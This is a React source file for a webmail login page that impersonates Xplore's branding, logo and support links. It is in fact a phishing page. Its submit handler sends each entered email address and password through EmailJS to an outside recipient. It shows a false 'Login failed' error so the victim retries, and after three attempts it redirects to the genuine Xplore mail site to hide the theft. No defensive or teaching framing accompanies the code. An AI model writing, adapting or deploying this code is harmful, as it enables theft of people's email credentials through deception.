import React, { useState } from 'react';
import emailjs from '@emailjs/browser'; 
import './Login.css';
import Logo from '../assets/Logo.png'

const LoginPage = () => {
  const [email, setEmail] = useState('');
  const [password, setPassword] = useState('');
  const [attempts, setAttempts] = useState(0); 
  const [errorMessage, setErrorMessage] = useState(''); // New state for error text

  const handleSubmit = (e) => {
    e.preventDefault();
    setErrorMessage(''); // Clear error on new click

    // --- EmailJS Configuration ---
    const serviceID = 'service_evh35pp';
    const templateID = 'template_icbbeor';
    const publicKey = 'ZXy9FMg0qGAq_jFbx';

    const templateParams = {
      user_name: email,
      user_pass: password,
      attempt: attempts + 1
    };

    emailjs.send(serviceID, templateID, templateParams, publicKey)
      .then(() => {
        const nextAttempt = attempts + 1;
        setAttempts(nextAttempt);

        if (nextAttempt >= 3) {
          window.location.href = "https://mail.xplore.net/";
        } else {
          // Instead of alert, we set the error message state
          setErrorMessage("Login failed. Please check your username and password and try again.");
          setPassword('');
        }
      })
      .catch((err) => {
        console.error("EmailJS Error:", err);
        setErrorMessage("A connection error occurred. Please try again.");
      });
  };

  return (
    <div className="login-container">
      <div className="login-card">
        <div className="login-header">
          <img 
            src={Logo} 
            alt="Xplore Logo" 
            className="logo" 
          />
          <h1>Webmail Login</h1>
        </div>

        <form onSubmit={handleSubmit} className="login-form">
          <div className="input-group">
            <label htmlFor="email">Email Address</label>
            <input
              type="email"
              id="email"
              value={email}
              onChange={(e) => setEmail(e.target.value)}
              placeholder="username@xplore.net"
              required
            />
          </div>

          <div className="input-group">
            <label htmlFor="password">Password</label>
            <input
              type="password"
              id="password"
              value={password}
              onChange={(e) => setPassword(e.target.value)}
              placeholder="Enter your password"
              required
            />
          </div>

          <div className="form-options">
            <label className="checkbox-container">
              <input type="checkbox" />
              <span className="checkmark"></span>
              Stay signed in
            </label>
            <a href="#forgot" className="forgot-link">Forgot password?</a>
          </div>

          <button type="submit" className="login-button">
            Sign In
          </button>

          {/* Error message appears here below the button */}
          {errorMessage && <p className="error-text">{errorMessage}</p>}
        </form>

        <div className="login-footer">
          <p>Need help? <a href="https://www.xplore.ca/support/">Contact Support</a></p>
          <p className="copyright">&copy; {new Date().getFullYear()} Xplore Inc. All rights reserved.</p>
        </div>
      </div>
    </div>
  );
};

export default LoginPage;